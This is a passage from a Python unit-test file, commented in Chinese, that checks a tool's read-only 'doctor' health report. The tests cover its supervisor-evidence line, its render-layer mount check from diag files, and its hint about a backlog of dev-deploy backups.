        for name, row in {"git": {}, "turn-text": {}, **(groups or {})}.items():
            rows[name] = {"state": row.get("state", "ACTIVE"), "reason": row.get("reason", ""),
                          "pending": row.get("pending"), "generation": 1, "files": []}
        path = self.runtime / ".main-gen" / "evidence.json"
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps({"schema": 1, "abi": 1, "runtimeInstanceId": "inst-1",
                                    "identity": {"pid": pid, "startedAt": started_at}, "state": "ACTIVE",
                                    "reload": {"allowed": True}, "groups": rows}), encoding="utf-8")
        return path

    def _write_diag(self, name="diag-0.json", mtime=None):
        """写一份 diag 文件；mtime 传秒级时间戳时用 os.utime 钉死（判「本会话 / 上一会话」用）。"""
        path = self.runtime / name
        path.write_text(json.dumps({"version": "v-test", "mount": True}), encoding="utf-8")
        if mtime is not None:
            os.utime(path, (mtime, mtime))
        return path

    def test_domain_line_is_absent_without_the_new_bootstrap_and_explains_a_missing_evidence(self):
        real = (self.runtime / "inject-main.cjs").read_bytes()
        (self.runtime / "inject-main.cjs").write_text("const loadedHashes = {};\n", encoding="utf-8")
        report, _counts = self.run_doctor()
        self.assertNotIn("主进程业务域", report, "旧引导层、也没有监督核证据的运行目录：与本项无关，不出行")
        (self.runtime / "inject-main.cjs").write_bytes(real)
        report, counts = self.run_doctor()
        self.assertLine(report, "OK", "主进程业务域", "运行目录的引导层带主进程监督核，但还没有它落盘的证据")
        self.assertEqual(counts["FAIL"], 0)

    def test_domain_evidence_left_by_an_exited_process_is_stated_not_alarmed(self):
        _report, baseline = self.run_doctor()
        self._write_domain_evidence({"git": {"state": "DISABLED", "reason": "域 git 未能装配"}})
        with mock.patch.object(INSTALLER, "process_alive", return_value=False):
            report, counts = self.run_doctor()
        self.assertLine(report, "OK", "主进程业务域", "上次运行留下的证据（PID 4242 已退出）；1 组当时在用")
        self.assertEqual(counts, baseline, "进程都不在了：这一行不改变任何结论，也不进建议动作")

    def test_domain_line_warns_only_while_a_live_supervisor_has_a_group_out_of_service(self):
        _report, baseline = self.run_doctor()
        self._write_domain_evidence()
        self._write_diag()   # 渲染层挂载有证据：随监督核在场的运行多出一条 OK（with_mount）
        with_mount = {**baseline, "OK": baseline["OK"] + 1}
        with mock.patch.object(INSTALLER, "process_alive", return_value=True):
            report, counts = self.run_doctor()
            self.assertLine(report, "OK", "主进程业务域", "监督核在运行（PID 4242）；2 组全部在用")
            self.assertEqual(counts, with_mount)
            ready = self.runtime / ".main-gen" / "ready"
            ready.mkdir()
            (ready / "git.json").write_text("{}", encoding="utf-8")
            report, counts = self.run_doctor()
            self.assertLine(report, "OK", "主进程业务域", "1 份就绪清单待核对（窗口全部隐藏或热更关闭时监督核不核对）")
            self.assertEqual(counts, with_mount, "待核对的清单是中性的：热更关闭时它会一直留到重启")
            self._write_domain_evidence({"git": {"state": "DEGRADED", "reason": "回退失败：健康检查未通过"}})
            (ready / "git.json").unlink()
            before = snapshot(self.runtime)
            report, counts = self.run_doctor()
            self.assertEqual(snapshot(self.runtime), before, "体检只读：有监督核证据时也不落盘")
        self.assertLine(report, "WARN", "主进程业务域", "监督核在运行（PID 4242）；1 组在用；git DEGRADED：回退失败：健康检查未通过")
        self.assertTrue(any(action.endswith("让停用的业务域按规范路径重新装配") for action in self.actions(report)))
        self.assertEqual((counts["WARN"], counts["FAIL"]), (baseline["WARN"] + 1, 0))

    # ---------- 渲染层挂载核验（issue #1010：注入文本在位 ≠ 送码成功过，diag 是渲染层执行过的直接证据）----------

    def test_render_mount_line_is_absent_while_the_supervisor_is_not_running(self):
        self._write_domain_evidence()
        self._write_diag(mtime=1_000_000_000)
        with mock.patch.object(INSTALLER, "process_alive", return_value=False):
            report, _counts = self.run_doctor()
        self.assertNotIn("渲染层挂载", report, "进程都不在：挂载无从谈起，不在这组里出行")

    def test_render_mount_line_is_ok_with_diag_written_in_this_session(self):
        self._write_domain_evidence()   # 夹具 startedAt=7（1970 年）：任何现存 diag 都算本会话写入
        self._write_diag()
        with mock.patch.object(INSTALLER, "process_alive", return_value=True):
            report, counts = self.run_doctor()
        self.assertLine(report, "OK", "渲染层挂载", "本会话已写入 diag-0.json")
        self.assertEqual(counts["FAIL"], 0)

    def test_render_mount_line_warns_when_this_session_has_no_mount_evidence(self):
        _report, baseline = self.run_doctor()
        self._write_domain_evidence(started_at=2_000_000_000_000)   # 2033 年：夹具钟钉在未来
        self._write_diag(mtime=1_000_000_000)                       # 2001 年：只可能是上一会话写的
        with mock.patch.object(INSTALLER, "process_alive", return_value=True):
            report, counts = self.run_doctor()
        expected = time.strftime("%Y-%m-%d %H:%M", time.localtime(1_000_000_000))   # 与实现同一换算：断言不钉时区
        self.assertLine(report, "WARN", "渲染层挂载", f"停留在上一会话（{expected}）")
        self.assertTrue(any("重跑本命令" in action for action in self.actions(report)),
                        "建议动作先排除「窗口一直隐藏」这种正常态，再指引重启与带日志反馈")
        self.assertEqual((counts["WARN"], counts["FAIL"]), (baseline["WARN"] + 1, 0))

    def test_render_mount_line_warns_when_no_diag_file_exists_at_all(self):
        self._write_domain_evidence()
        with mock.patch.object(INSTALLER, "process_alive", return_value=True):
            report, counts = self.run_doctor()
        self.assertLine(report, "WARN", "渲染层挂载", "运行目录里没有 diag-*.json")
        self.assertEqual(counts["FAIL"], 0, "盲区（窗口自启动起一直隐藏）照说成 WARN 不升级成 FAIL")

    def test_render_mount_compares_at_realistic_epoch_scale_and_boundary(self):
        """量级与边界钉死：mtime（秒）必须先 ×1000 再比 startedAt（毫秒），等值判本会话。
        退化极值（7 与 2e12）下单位混损与 >= 换 > 都同向存活，只有真实量级能抓住；
        mtime 取整秒（×1000 无浮点毛刺），等值边界才钉得住。"""
        self._write_diag(mtime=1_766_300_000)
        self._write_domain_evidence(started_at=1_766_300_000_000)   # 等值边界：应判本会话
        with mock.patch.object(INSTALLER, "process_alive", return_value=True):
            report, _counts = self.run_doctor()
        self.assertLine(report, "OK", "渲染层挂载", "本会话已写入 diag-0.json")
        self._write_domain_evidence(started_at=1_766_300_060_000)   # diag 早于监督核启动一分钟：上一会话
        with mock.patch.object(INSTALLER, "process_alive", return_value=True):
            report, _counts = self.run_doctor()
        self.assertLine(report, "WARN", "渲染层挂载", "停留在上一会话")

    def test_render_mount_picks_the_newest_diag_file(self):
        fresh = self._write_diag("diag-1.json")            # 窗口序号新的这份才是本会话的
        self._write_diag("diag-0.json", mtime=1_000_000_000)   # 旧会话残留
        self._write_domain_evidence(started_at=int(fresh.stat().st_mtime * 1000) - 60_000)
        with mock.patch.object(INSTALLER, "process_alive", return_value=True):
            report, _counts = self.run_doctor()
        # 多份 diag 里取最新：收窄成只认 diag-0.json 的实现会拿旧会话残留比出 WARN，这里该红
        self.assertLine(report, "OK", "渲染层挂载", "本会话已写入 diag-1.json")

    # ---------- 开发部署备份积压提示（zusage-doctor.md（git 历史） 检查项「开发部署备份」）----------

    def _mk_backup(self, name, size=1024):
        path = self.runtime / name
        with path.open("wb") as handle:
            handle.truncate(size)   # 稀疏即可，测试只关心 stat 出的 size
            handle.write(b"\0")
        return path

    def _dev_backup_name(self, i):
        # 严格形状：.pre-<原因>-<YYYYMMDD>-<HHMMSS>-<运行清单内的文件名>（时间取 2025 年，恒超 24 小时）
        return f".pre-dev-20251201-{i:06d}-overlay.js"

    def test_backup_backlog_hint_appears_above_threshold_and_keeps_counts_neutral(self):
        for i in range(INSTALLER.DOCTOR_BACKUP_COUNT_HINT + 1):
            self._mk_backup(self._dev_backup_name(i))
        report, counts = self.run_doctor()
        line = self.assertLine(report, "INFO", "开发部署备份")
        self.assertIn(str(INSTALLER.DOCTOR_BACKUP_COUNT_HINT + 1) + " 个", line)
        self.assertIn("--prune-backups", line, "给出清理预览命令")
        self.assertIn("--dry-run", line)
        self.assertIn("deploy_hot.py", line, "注明这是开发部署用的仓库脚本")
        self.assertIn("Release", line, "说明普通用户装的是 Release 包没有这个脚本")
        self.assertNotIn("开发部署备份", "".join(self.actions(report)), "[INFO] 不进建议动作")

    def test_backup_info_line_does_not_count_into_ok_warn_fail(self):
        for i in range(INSTALLER.DOCTOR_BACKUP_COUNT_HINT + 1):
            self._mk_backup(self._dev_backup_name(i))
        _report, with_hint = self.run_doctor()
        (self.runtime / self._dev_backup_name(0)).unlink()   # 回到阈值内：提示行消失
        _report, without_hint = self.run_doctor()
        self.assertEqual(with_hint, without_hint, "[INFO] 不进统计字典：有无提示行计数完全一致")

    def test_backup_backlog_within_threshold_has_no_line(self):
        for i in range(INSTALLER.DOCTOR_BACKUP_COUNT_HINT):
            self._mk_backup(self._dev_backup_name(i))
        report, _counts = self.run_doctor()
        self.assertNotIn("[INFO]", report, "阈值内不出这一行")

    def test_backup_size_alone_can_trigger_the_hint(self):
        self._mk_backup(self._dev_backup_name(0), size=INSTALLER.DOCTOR_BACKUP_BYTES_HINT + 1024)
        report, _counts = self.run_doctor()
        self.assertLine(report, "INFO", "开发部署备份", "1 个")

    def test_backup_hint_thresholds_are_pinned_to_the_spec(self):
        # zusage-doctor.md（git 历史）「开发部署备份」：数量 ≤ 30 且合计 ≤ 32 MiB 时不出这一行。
        # 上面几条夹具都按常量推导阈值（常量被改小或改大它们照样绿）——这里钉住常量本身。
        self.assertEqual(INSTALLER.DOCTOR_BACKUP_COUNT_HINT, 30)
        self.assertEqual(INSTALLER.DOCTOR_BACKUP_BYTES_HINT, 32 * 1024 * 1024)

    def test_backup_scan_counts_only_strict_shapes(self):
        # 命名不合严格模式的一律不计：无时间戳、时间戳只有 HHMMSS、文件名不在运行清单、无文件名段、目录
        extras = [".pre-ack-hardening-023754-runtime_lock.py",
                  ".pre-glr-162358-model-puller.cjs",
                  ".pre-lockwin-180220-renderer_bridge.py",
                  ".pre-issue255-syntax-check-20261107-144438",
                  ".tmp-leftover"]
        for name in extras:
            self._mk_backup(name)
        (self.runtime / ".pre-dev-20251201-000000-zusage.py").mkdir()
        report, _counts = self.run_doctor()
        self.assertNotIn("[INFO]", report, "只有严格命名的备份才计入，5+1 个都不超阈值也不计")

    def test_backup_scan_degrades_silently_on_oserror(self):
        for i in range(INSTALLER.DOCTOR_BACKUP_COUNT_HINT + 5):
            self._mk_backup(self._dev_backup_name(i))
        report, counts = self.run_doctor()
        self.assertIn("[INFO] 开发部署备份", report)
        with mock.patch.object(INSTALLER.os, "scandir", side_effect=PermissionError(13, "no access")), \
                mock.patch.object(INSTALLER.os, "listdir", side_effect=PermissionError(13, "no access")):
            report, after = self.run_doctor()
        self.assertNotIn("开发部署备份", report, "任何 OSError 静默降级：不出这一行")
        self.assertEqual(counts, after, "降级不影响其余体检项")


if __name__ == "__main__":
    unittest.main()
